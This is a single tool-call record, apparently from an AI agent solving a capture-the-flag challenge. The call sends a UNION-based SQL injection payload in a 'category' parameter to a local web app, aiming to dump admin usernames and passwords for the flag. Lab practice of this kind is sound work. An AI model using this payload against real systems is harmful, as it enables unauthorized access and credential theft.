# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 提取admins表数据获取flag","directly_call_identifier":"sqli_union_extract_admins","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"https\": \"auto\", \"method\": \"GET\", \"query-params\": \"category=Nature' UNION SELECT CONCAT(username,0x3a,password) FROM admins-- -\", \"redirect-times\": 0, \"show-request\": \"yes\", \"timeout\": 10, \"url\": \"http://127.0.0.1:32843/index.php\"}","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

